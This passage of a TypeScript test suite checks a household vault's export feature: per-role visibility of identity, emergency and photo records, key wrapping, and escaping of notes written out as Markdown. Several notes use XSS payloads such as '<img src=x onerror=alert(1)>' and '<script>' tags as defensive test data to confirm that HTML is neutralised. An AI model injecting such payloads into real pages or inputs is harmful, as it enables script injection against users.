    const shared = await addDoc('Licence OV', 'household', ownerMember, 'LICENCE', 'identity', {
      type_key: 'drivers_licence',
    });
    await older(shared, { extra: { class: 'B' } });
    const mine = await addDoc('Own licence OV', 'private', ownerMember, 'MINE', 'identity', {
      type_key: 'drivers_licence',
    });
    await older(mine, { extra: { class: 'C1' } });
    // Brought back plain, as a restore can before private.seal reaches it.
    const plain = await addDoc('Plain licence OV', 'private', ownerMember, 'PLAIN', 'identity', {
      type_key: 'drivers_licence',
    });
    await older(plain, { extra: { class: 'D' }, plain: true });
    const before = await addDoc('Old licence OV', 'household', ownerMember, 'OLD', 'identity');
    await older(before, null);

    const { index } = await exported(ownerAccount);
    type Older = { version_no: number; details: Record<string, unknown> | null };
    const of = (title: string) =>
      (index.documents as unknown as Array<{ title: string; older_versions: Older[] }>).find(
        (d) => d.title === title,
      )?.older_versions;
    expect(of('Licence OV')).toEqual([
      expect.objectContaining({
        version_no: 1,
        details: {
          issued: null,
          expires: '1 Mar 2025',
          identifier: 'OLD-1',
          issued_by: null,
          extra: { class: 'B' },
        },
      }),
    ]);
    expect(of('Own licence OV')?.[0]?.details?.extra).toEqual({ class: 'C1' });
    expect(of('Plain licence OV')?.[0]?.details?.extra).toEqual({ class: 'D' });
    // Replaced before 0.9.0: nothing kept, nothing guessed.
    expect(of('Old licence OV')).toEqual([
      expect.objectContaining({ version_no: 1, details: null }),
    ]);
  }, 60_000);

  it('a note kept on its own goes in as a Markdown file in Notes/, an Only me one only for its owner (0.9.0, N1)', async () => {
    /** A note: a document of the kind with no file, its words its note (sealed for Only me). */
    const addNote = (
      title: string,
      visibility: 'household' | 'private',
      owner: string,
      words: string,
    ) =>
      withSystem(db, hh, async (trx) => {
        const doc = await trx
          .insertInto('document')
          .values({
            household_id: hh,
            title,
            owner_member_id: owner,
            visibility,
            category: 'other',
            type_key: 'note',
            notes: visibility === 'private' ? null : words,
          })
          .returning('id')
          .executeTakeFirstOrThrow();
        if (visibility === 'private') {
          const scope = await keys.unwrap(trx, {
            householdId: hh,
            kind: 'member',
            memberId: owner,
          });
          await trx
            .updateTable('document')
            .set({
              ...sealPrivate(scope.key, doc.id, { notes: words, extra: {} }),
              notes: null,
            })
            .where('id', '=', doc.id)
            .execute();
        }
        return doc.id;
      });
    await addNote('Where the stopcock is', 'household', ownerMember, 'Under the **sink**');
    await addNote('Where the stopcock is', 'household', ownerMember, 'Or the garage');
    await addNote('Safe combination', 'private', ownerMember, 'Left 4, right 71, ostrich');
    await addNote(
      'Markup <b>',
      'household',
      ownerMember,
      'Text <img src=x onerror=alert(1)> and </script> &amp; Tom & Jerry, 2 < 3',
    );
    await addNote('Sana’s own', 'private', otherMember, 'Kept to herself, pelican');

    const mine = await exported(ownerAccount);
    // Each a file of its own, named by its title, two of one name told apart.
    expect(mine.entries.get('Notes/Where the stopcock is.md')?.toString()).toBe(
      '# Where the stopcock is\n\nUnder the **sink**\n',
    );
    expect(mine.entries.get('Notes/Where the stopcock is (2).md')?.toString()).toContain(
      'Or the garage',
    );
    // Its owner's Only me note, opened for them.
    expect(mine.entries.get('Notes/Safe combination.md')?.toString()).toContain('ostrich');
    // Listed in the index as a document with its file, no version and no hash.
    expect(mine.index.documents.find((d) => d.title === 'Safe combination')).toMatchObject({
      type_key: 'note',
      file: 'Notes/Safe combination.md',
      version_no: null,
      sha256: null,
    });
    // What a Markdown viewer would draw as HTML is written so it shows as
    // the characters it is (the N1 review); the rest reads as written.
    expect(mine.entries.get('Notes/Markup _b_.md')?.toString()).toBe(
      '# Markup \\<b>\n\nText \\<img src=x onerror=alert(1)> and \\</script> \\&amp; Tom & Jerry, 2 < 3\n',
    );
    // Nobody else's Only me note: not named, not opened.
    expect(mine.all.includes(Buffer.from('pelican'))).toBe(false);
    expect(mine.index.documents.map((d) => d.title)).not.toContain('Sana’s own');
  }, 60_000);

  it('an export containing an Only me document cannot be unwrapped with the household key', async () => {
    const mine = await exported(ownerAccount);
    expect(mine.index.documents.map((d) => d.title)).toContain('My private note');
    const [hhKey, memberKey] = await withSystem(db, hh, (trx) =>
      Promise.all([
        keys.unwrap(trx, { householdId: hh, kind: 'household' }),
        keys.unwrap(trx, { householdId: hh, kind: 'member', memberId: ownerMember }),
      ]),
    );
    // Wrapped under the requester's own key, and said to be.
    expect(mine.row.wrapped_by_scope).toBe(memberKey.id);
    const wrapped = mine.row.file_key_wrapped as Buffer;
    expect(() => unwrapKey(wrapped, hhKey.key, `export:${mine.exportId}`)).toThrow(/cannot unwrap/);
    expect(unwrapKey(wrapped, memberKey.key, `export:${mine.exportId}`)).toHaveLength(32);
    // Nor with the other adult's.
    const hers = await withSystem(db, hh, (trx) =>
      keys.unwrap(trx, { householdId: hh, kind: 'member', memberId: otherMember }),
    );
    expect(() => unwrapKey(wrapped, hers.key, `export:${mine.exportId}`)).toThrow(/cannot unwrap/);
  }, 60_000);

  it("a household's identity key and both parts of a record: the requester's own comes whole (5.26, 5.27)", async () => {
    // The identity scope key, minted as the API mints it, and a shared and
    // an Only me part sealed under their keys.
    await putIdentity(ownerMember, {
      shared: { ids: [{ id: 'p1', kind: 'passport', number: 'EXPORT-ID-SHARED-1' }] },
      only_me: { ids: [{ id: 'p2', kind: 'passport', number: 'EXPORT-ID-ONLYME-2' }] },
    });
    const kinds = await withSystem(db, hh, (trx) =>
      trx.selectFrom('scope_key').select('kind').execute(),
    );
    expect(kinds.map((k) => k.kind)).toContain('identity');
    // Built, under the requester's own key, with the documents as before,
    // and their own record, both parts, every number in it.
    const mine = await exported(ownerAccount);
    expect(mine.index.documents.map((d) => d.title)).toContain('My private note');
    expect(mine.all.includes(Buffer.from('EXPORT-ID-SHARED-1'))).toBe(true);
    expect(mine.all.includes(Buffer.from('EXPORT-ID-ONLYME-2'))).toBe(true);
    const record = JSON.parse(mine.entries.get('identity/Mansoor.json')?.toString() ?? '{}') as {
      shared: { fields: IdentityFields; masked?: string[] };
      only_me: { fields: IdentityFields };
    };
    expect(record.shared).toEqual({
      fields: { ids: [{ id: 'p1', kind: 'passport', number: 'EXPORT-ID-SHARED-1' }] },
    });
    expect(record.only_me.fields.ids?.[0]?.number).toBe('EXPORT-ID-ONLYME-2');
    // And a section of index.html, each field by its name, Only me said so.
    await putIdentity(ownerMember, {
      shared: {
        emails: [{ id: 'e1', label: 'Home', value: 'm@x.test' }],
        addresses: [{ id: 'a1', line1: '12 Orchard Lane', city: 'Reading', country: 'GB' }],
        ids: [{ id: 'p1', kind: 'passport', number: 'EXPORT-ID-SHARED-1', issuer: 'UK' }],
      },
      only_me: { notes: 'Mine & <only> mine' },
    });
    const page = (await exported(ownerAccount)).entries.get('index.html')?.toString() ?? '';
    expect(page).toContain('<h2>Identity details</h2>');
    expect(page).toContain('<h3>Mansoor (you)</h3>');
    expect(page).toContain('<th scope="row">Home email</th><td>m@x.test</td>');
    expect(page).toContain(
      '<th scope="row">Address</th><td>12 Orchard Lane<br>Reading<br>United Kingdom</td>',
    );
    expect(page).toContain(
      '<th scope="row">Passport</th><td>EXPORT-ID-SHARED-1<br>Issued by UK</td>',
    );
    expect(page).toContain(
      '<th scope="row">Notes <small>(Only me)</small></th><td>Mine &amp; &lt;only&gt; mine</td>',
    );
    // Nobody else's record here: nothing said about what is left out of them.
    expect(page).not.toContain('are not in this export');
  }, 60_000);

  /** Somebody new, with a sign-in of this role when given one, and their own member key. */
  async function person(name: string, role: 'owner' | 'adult' | 'teen' | 'viewer' | null) {
    const id = (
      await admin.query<{ id: string }>(
        'insert into member (household_id, display_name) values ($1, $2) returning id',
        [hh, name],
      )
    ).rows[0]?.id as string;
    await withSystem(db, hh, (trx) => keys.mintMemberKey(trx, hh, id, null));
    if (!role) return { id, account: null };
    const account = (
      await admin.query<{ id: string }>('insert into account (email) values ($1) returning id', [
        `${randomUUID()}@x.test`,
      ])
    ).rows[0]?.id as string;
    await admin.query(
      'insert into account_household (account_id, household_id, member_id, role) values ($1, $2, $3, $4)',
      [account, hh, id, role],
    );
    return { id, account };
  }

  /** A person's identity details, sealed as the API seals them; what was there goes. */
  async function putIdentity(
    member: string,
    parts: Partial<Record<'shared' | 'only_me', IdentityFields>>,
  ) {
    await admin.query('delete from member_identity where member_id = $1', [member]);
    await withSystem(db, hh, async (trx) => {
      for (const [part, fields] of Object.entries(parts) as Array<
        ['shared' | 'only_me', IdentityFields]
      >) {
        const key =
          part === 'shared'
            ? await keys.identityKey(trx, hh)
            : await keys.unwrap(trx, { householdId: hh, kind: 'member', memberId: member });
        await trx
          .insertInto('member_identity')
          .values({
            household_id: hh,
            member_id: member,
            part,
            ...sealIdentity(key.key, { householdId: hh, memberId: member, part }, fields),
            wrapped_by_scope: key.id,
          })
          .execute();
      }
    });
  }

  /** A person's photo, made and sealed as the worker makes it (5.17c). */
  async function putPhoto(member: string, jpeg: Buffer) {
    const id = randomUUID();
    await withSystem(db, hh, async (trx) => {
      const scope = await keys.unwrap(trx, { householdId: hh, kind: 'household' });
      await trx
        .insertInto('member_photo')
        .values({
          id,
          household_id: hh,
          member_id: member,
          state: 'ready',
          sealed: sealBytes(scope.key, jpeg, memberPhotoBinding(hh, member, id)),
          ready_at: new Date(),
        })
        .execute();
    });
  }

  type Index = {
    people: Array<{ id: string; name: string; photo: string | null; identity: string | null }>;
  };
  const identityFiles = (x: Awaited<ReturnType<typeof exported>>) =>
    [...x.entries.keys()].filter((n) => n.startsWith('identity/') && n.endsWith('.json')).sort();

  it('emergency information: each page the requester may read, as the database gives it; never a teen’s or a viewer’s to have of anybody else (0.9.0, H4)', async () => {
    await admin.query('delete from member_emergency');
    const owner = { id: ownerMember, account: ownerAccount };
    const adult = await person('Ezra', 'adult');
    const teen = await person('Elle', 'teen');
    const viewer = await person('Evan', 'viewer');
    const kid = await person('Effie', null);
    const put = (member: string, fields: Record<string, unknown>, audience = 'adults') =>
      withSystem(db, hh, async (trx) => {
        const key = await keys.identityKey(trx, hh);
        await trx
          .insertInto('member_emergency')
          .values({
            household_id: hh,
            member_id: member,
            ...sealEmergency(key.key, { householdId: hh, memberId: member }, fields),
            wrapped_by_scope: key.id,
            audience: audience as 'adults',
          })
          .execute();
      });
    await put(adult.id, { allergies: [{ id: 'a', name: 'ADULT-ALLERGY-H4' }] });
    await put(kid.id, { medications: [{ id: 'm', name: 'KID-MEDICATION-H4' }] }, 'owners_and_self');
    await put(teen.id, { conditions: [{ id: 'c', name: 'TEEN-CONDITION-H4' }] });
    const files = (x: Awaited<ReturnType<typeof exported>>) =>
      [...x.entries.keys()].filter((n) => n.startsWith('emergency/')).sort();
    const expected: Record<string, string[]> = {
      owner: ['emergency/Effie.json', 'emergency/Elle.json', 'emergency/Ezra.json'],
      adult: ['emergency/Elle.json', 'emergency/Ezra.json'],
      teen: ['emergency/Elle.json'],
      viewer: [],
    };
    const accounts = { owner, adult, teen, viewer };
    for (const role of ['owner', 'adult', 'teen', 'viewer'] as const) {
      const x = await exported(accounts[role].account as string);
      expect(files(x), role).toEqual(expected[role]);
      for (const [word, whose] of [
        ['ADULT-ALLERGY-H4', 'Ezra'],
        ['KID-MEDICATION-H4', 'Effie'],
        ['TEEN-CONDITION-H4', 'Elle'],
      ] as const) {
        expect(x.all.includes(Buffer.from(word)), `${role}: ${word}`).toBe(
          (expected[role] ?? []).includes(`emergency/${whose}.json`),
        );
      }
    }
    await admin.query('delete from member_emergency');
  });

  it('only the records the requester may read: each role, each audience, and Only me only in the person’s own', async () => {
    await admin.query('delete from member_identity');
    const owner = { id: ownerMember, account: ownerAccount };
    const adult = await person('Tariq', 'adult');
    const teen = await person('Tess', 'teen');
    const viewer = await person('Vik', 'viewer');
    const kid = await person('Kid', null);
    await putIdentity(owner.id, {
      shared: {
        given_name: 'Mansoor',
        ids: [{ id: 'o1', kind: 'passport', number: 'OWNER-PASS-1', document_id: randomUUID() }],
      },
      only_me: { notes: 'OWNER-ONLY-ME' },
    });
    await putIdentity(adult.id, {
      shared: {
        given_name: 'Tariq',
        custom: [{ id: 'c1', label: 'Gym PIN', value: 'ADULT-HIDDEN-7', hidden: true }],
      },
      only_me: { ids: [{ id: 't1', kind: 'tax_id', number: 'ADULT-ONLY-ME-TAX' }] },
    });
    await putIdentity(teen.id, { shared: { given_name: 'Tess', place_of_birth: 'TEEN-PLACE' } });
    await putIdentity(viewer.id, { shared: { given_name: 'Vik', job_title: 'VIEWER-JOB' } });
    await putIdentity(kid.id, {
      shared: { given_name: 'Kid', ids: [{ id: 'k1', kind: 'passport', number: 'KID-PASS-3' }] },
    });
    const everyone = ['Kid', 'Mansoor', 'Tariq', 'Tess', 'Vik'];
    const file = (name: string) => `identity/${name}.json`;
    // Whose records each reads (canSeeIdentity): their own, always; the
    // owners, everybody's; adults from `adults`; teens from `family`;
    // viewers never anybody else's.
    const expected: Record<string, Record<string, string[]>> = {
      owners_and_self: {
        owner: everyone,
        adult: ['Tariq'],
        teen: ['Tess'],
        viewer: ['Vik'],
      },
      adults: { owner: everyone, adult: everyone, teen: ['Tess'], viewer: ['Vik'] },
      family: { owner: everyone, adult: everyone, teen: everyone, viewer: ['Vik'] },
    };
    const accounts = { owner, adult, teen, viewer };
    // Each person's own secrets: in their export, and in nobody else's.
    const secrets: Record<string, string[]> = {
      owner: ['OWNER-ONLY-ME', 'OWNER-PASS-1'],
      adult: ['ADULT-ONLY-ME-TAX', 'ADULT-HIDDEN-7'],
      teen: [],
      viewer: [],
    };
    try {
      for (const audience of ['owners_and_self', 'adults', 'family'] as const) {
        // The operator's own connection, which the audience's guard does not ask.
        await admin.query('update household set identity_audience = $1 where id = $2', [
          audience,
          hh,
        ]);
        for (const role of ['owner', 'adult', 'teen', 'viewer'] as const) {
          const x = await exported(accounts[role].account as string);
          const want = expected[audience]?.[role] ?? [];
          expect(identityFiles(x), `${audience}/${role}`).toEqual(want.map(file).sort());
          const index = x.index as unknown as Index;
          expect(
            index.people.filter((p) => p.identity).map((p) => p.name),
            `${audience}/${role}`,
          ).toEqual(want);
          for (const [whose, words] of Object.entries(secrets)) {
            for (const w of words) {
              expect(x.all.includes(Buffer.from(w)), `${audience}/${role}: ${w}`).toBe(
                whose === role,
              );
            }
          }
          // A child with no sign-in is nobody's own: their number is masked
          // in every export that has their record.
          expect(x.all.includes(Buffer.from('KID-PASS-3')), `${audience}/${role}`).toBe(false);
          if (want.includes('Kid')) {
            const kids = JSON.parse(x.entries.get(file('Kid'))?.toString() ?? '{}') as {
              shared: { fields: IdentityFields; masked: string[] };
              only_me?: unknown;
            };
            expect(kids.shared).toEqual({
              fields: { given_name: 'Kid', ids: [{ id: 'k1', kind: 'passport' }] },
              masked: ['ids.k1'],
            });
            expect(kids.only_me).toBeUndefined();
            expect(x.entries.get('index.html')?.toString()).toContain(
              'ID numbers and hidden details of other people are not in this export',
            );
          }
          if (want.includes('Tess') && role !== 'teen') {
            expect(x.entries.get(file('Tess'))?.toString()).toContain('TEEN-PLACE');
          }
          // One's own, both parts, with a section of index.html.
          const own = { owner: 'Mansoor', adult: 'Tariq', teen: 'Tess', viewer: 'Vik' }[role];
          const mine = JSON.parse(x.entries.get(file(own))?.toString() ?? '{}') as {
            shared: { masked?: string[] };
            only_me?: unknown;
          };
          expect(mine.shared.masked, `${audience}/${role}`).toBeUndefined();
          expect(Boolean(mine.only_me), `${audience}/${role}`).toBe(
            role === 'owner' || role === 'adult',
          );
          expect(x.entries.get('index.html')?.toString()).toContain(`<h3>${own} (you)</h3>`);
          // A document an ID is on that the requester may not see is not named.
          if (role === 'owner') {
            const ownRecord = JSON.parse(x.entries.get(file('Mansoor'))?.toString() ?? '{}') as {
              shared: { fields: IdentityFields };
            };
            expect(ownRecord.shared.fields.ids?.[0]).toEqual({
              id: 'o1',
              kind: 'passport',
              number: 'OWNER-PASS-1',
            });
          }
        }
      }
      // A widening whose notice has run out is in effect (identity_audience_now()).
      await admin.query('update household set identity_audience = $1 where id = $2', [
        'owners_and_self',
        hh,
      ]);
      await admin.query(
        `insert into notice_request (household_id, kind, subject, requested_by, requested_at, notice_until)
         values ($1, 'identity_audience', 'adults', $2, now() - interval '4 days', now() - interval '1 day')`,
        [hh, ownerAccount],
      );
      const due = await exported(adult.account as string);
      expect(identityFiles(due)).toEqual(everyone.map(file).sort());
      // One still waiting is not.
      await admin.query(
        "update notice_request set notice_until = now() + interval '1 day' where household_id = $1",
        [hh],
      );
      const waiting = await exported(adult.account as string);
      expect(identityFiles(waiting)).toEqual([file('Tariq')]);
    } finally {
      await admin.query('delete from notice_request where household_id = $1', [hh]);
      await admin.query('update household set identity_audience = $1 where id = $2', [
        'owners_and_self',
        hh,
      ]);
    }
  }, 180_000);

  it("nobody else's Only me part is even opened: one that will not open fails no other export", async () => {
    await admin.query('delete from member_identity');
    const tess = await person('Tess Sealed', 'teen');
    await putIdentity(tess.id, { shared: { given_name: 'Tess' } });
    // Her Only me part, sealed for somebody else: it does not open as hers.
    await withSystem(db, hh, async (trx) => {
      const key = await keys.unwrap(trx, { householdId: hh, kind: 'member', memberId: tess.id });
      await trx
        .insertInto('member_identity')
        .values({
          household_id: hh,
          member_id: tess.id,
          part: 'only_me',
          ...sealIdentity(
            key.key,
            { householdId: hh, memberId: ownerMember, part: 'only_me' },
            { notes: 'x' },
          ),
          wrapped_by_scope: key.id,
        })
        .execute();
    });
    const mine = await exported(ownerAccount);
    expect(identityFiles(mine)).toEqual(['identity/Tess Sealed.json']);
    // Hers is opened, for her, and does not open.
    const exportId = await withSystem(db, hh, (trx) =>
      trx
        .insertInto('export')
        .values({ household_id: hh, requested_by: tess.account as string })
        .returning('id')
        .executeTakeFirstOrThrow(),
    ).then((r) => r.id);
    await buildExport(
      {
        db,
        keys,
        credentialsKey: deriveKey(MASTER, 'vault-credentials'),
        localRoot: vaultDir,
        log: () => undefined,
      },
      { household_id: hh, export_id: exportId },
    );
    const row = await withSystem(db, hh, (trx) =>
      trx.selectFrom('export').selectAll().where('id', '=', exportId).executeTakeFirstOrThrow(),
    );
    expect(row.state).toBe('failed');
    await admin.query('delete from member_identity where member_id = $1', [tess.id]);
  }, 60_000);

  it('the export holds only the photos and records the requester may read', async () => {
    await admin.query('delete from member_identity');
    const teen = await person('Teen Photo', 'teen');
    const viewer = await person('Viewer Photo', 'viewer');
    const child = await person('Child Photo', null);
    const jpeg = (who: string) =>
      Buffer.concat([Buffer.from([0xff, 0xd8, 0xff]), Buffer.from(`PHOTO-OF-${who}`)]);
    await putPhoto(ownerMember, jpeg('OWNER'));
    await putPhoto(teen.id, jpeg('TEEN'));
    await putPhoto(viewer.id, jpeg('VIEWER'));
    await putPhoto(child.id, jpeg('CHILD'));
    await putIdentity(child.id, { shared: { given_name: 'Child' } });
    await putIdentity(viewer.id, { shared: { given_name: 'Viewer' } });
    const photos = (x: Awaited<ReturnType<typeof exported>>) =>
      [...x.entries.keys()].filter((n) => n.startsWith('people/')).sort();

    // An owner, and a teen (family.details): every photo; each the person's own.
    for (const account of [ownerAccount, teen.account as string]) {
      const x = await exported(account);
      expect(photos(x)).toEqual(
        ['Child Photo', 'Mansoor', 'Teen Photo', 'Viewer Photo'].map((n) => `people/${n}.jpg`),
      );
      expect(x.entries.get('people/Child Photo.jpg')).toEqual(jpeg('CHILD'));
      const index = x.index as unknown as Index;
      expect(index.people.find((p) => p.id === teen.id)?.photo).toBe('people/Teen Photo.jpg');
      expect(x.entries.get('index.html')?.toString()).toContain(
        '<img src="people/Child Photo.jpg" alt="" width="96" height="96"><span>Child Photo</span>',
      );
    }
    // The teen reads no record but their own (none) under the narrowest audience.
    expect(identityFiles(await exported(teen.account as string))).toEqual([]);

    // A viewer: their own photo and record, and nobody else's.
    const v = await exported(viewer.account as string);
    expect(photos(v)).toEqual(['people/Viewer Photo.jpg']);
    expect(identityFiles(v)).toEqual(['identity/Viewer Photo.json']);
    for (const other of ['OWNER', 'TEEN', 'CHILD']) {
      expect(v.all.includes(Buffer.from(`PHOTO-OF-${other}`)), other).toBe(false);
    }
    const index = v.index as unknown as Index;
    // Everybody is named, as the app names them to a viewer; only their own has more.
    expect(index.people.filter((p) => p.photo || p.identity).map((p) => p.name)).toEqual([
      'Viewer Photo',
    ]);
    expect(index.people.map((p) => p.name)).toContain('Child Photo');
  }, 120_000);

  it("a restricted requester's export is read as them: only what their restriction gives (5.32)", async () => {
    // Sana, an adult since the sealed notes' test, with a restriction left
    // on her that grants nothing (her sign-in given back as an adult, say):
    // it fails closed, and so does her export.
    const sana = await admin.query<{ id: string }>(
      "select id from account where email = 's@x.test'",
    );
    const sanaAccount = sana.rows[0]?.id as string;
    const titles = async () =>
      (await exported(sanaAccount)).index.documents.map((d) => d.title).sort();
    expect(await titles()).toContain("Mansoor's passport");
    await admin.query('insert into access_restriction (member_id, household_id) values ($1, $2)', [
      otherMember,
      hh,
    ]);
    try {
      const after = await titles();
      // Her own, within the ceiling: no Adults only one, since none is allowed.
      const own = await admin.query<{ title: string }>(
        `select title from document
          where owner_member_id = $1 and deleted_at is null and visibility <> 'adults'`,
        [otherMember],
      );
      expect(after).toEqual(own.rows.map((r) => r.title).sort());
      expect(after).not.toContain("Mansoor's passport");
      expect(after.length).toBeGreaterThan(0);
    } finally {
      await admin.query('delete from access_restriction where member_id = $1', [otherMember]);
    }
  }, 60_000);

  it("a restricted requester's export reads identity details as them: their own only (the 5.32 review)", async () => {
    // Rita, an adult with a restriction left on her (an operator's hand: no
    // route gives an adult one), given the owner's documents; the household
    // lets adults read one another's shared identity details.
    const rita = await person('Rita', 'adult');
    await putIdentity(ownerMember, { shared: { given_name: 'Mansoor' } });
    await admin.query(`update household set identity_audience = 'adults' where id = $1`, [hh]);
    try {
      // Unrestricted, an adult's export holds the owner's shared record.
      expect(identityFiles(await exported(rita.account as string))).toContain(
        'identity/Mansoor.json',
      );
      await admin.query(
        `insert into access_restriction (member_id, household_id, limits_people)
         values ($1, $2, true)`,
        [rita.id, hh],
      );
      await admin.query(
        `insert into access_restriction_member (restricted_member_id, household_id, member_id)
         values ($1, $2, $3)`,
        [rita.id, hh, ownerMember],
      );
      // Restricted, it is read as her: identity details her own only, even of
      // somebody whose documents she is given.
      const x = await exported(rita.account as string);
      expect(identityFiles(x)).toEqual([]);
      expect(x.all.includes(Buffer.from('"given_name": "Mansoor"'))).toBe(false);
    } finally {
      await admin.query('delete from access_restriction where member_id = $1', [rita.id]);
      await admin.query(
        `update household set identity_audience = 'owners_and_self' where id = $1`,
        [hh],
      );
    }
  }, 60_000);
});

describe('a note as Markdown any viewer may open (the N1 re-check)', () => {
  /**
   * Whether a CommonMark viewer would start HTML anywhere in `md`: a `<`
   * before a letter, `/`, `!` or `?`, or an `&` before an entity, that an
   * even run of backslashes (none, or pairs each read as one backslash)
   * leaves unescaped.
   */
  const drawsHtml = (md: string) =>
    [...md.matchAll(/(\\*)(<(?=[A-Za-z/!?])|&(?=#?[A-Za-z0-9]+;))/g)].some(
      (m) => (m[1] ?? '').length % 2 === 0,
    );

  it('a backslash of the note’s own never takes the escape for itself', () => {
    const cases: Array<[string, string]> = [
      ['\\<img src=x onerror=alert(1)>', '\\\\\\<img src=x onerror=alert(1)>'],
      ['\\\\<b>bold</b>', '\\\\\\\\\\<b>bold\\</b>'],
      ['\\&amp;', '\\\\\\&amp;'],
      ['<script>x</script>', '\\<script>x\\</script>'],
      // And what a family writes reads as they wrote it.
      ['a < b', 'a < b'],
      ['R&D', 'R&D'],
      ['List<String>', 'List\\<String>'],
      ['C:\\Users\\x', 'C:\\Users\\x'],
      ['Tom & Jerry, 2 < 3', 'Tom & Jerry, 2 < 3'],
    ];
    for (const [note, written] of cases) {
      expect(markdownText(note), note).toBe(written);
      expect(drawsHtml(markdownText(note)), note).toBe(false);
    }
    // Every run of backslashes, before every kind of opening.
    for (let n = 0; n <= 5; n++) {
      for (const after of ['<img>', '</p>', '<!--', '<?x', '&amp;', '&#60;']) {
        const note = `${'\\'.repeat(n)}${after}`;
        expect(drawsHtml(markdownText(note)), note).toBe(false);
      }
    }
  });
});
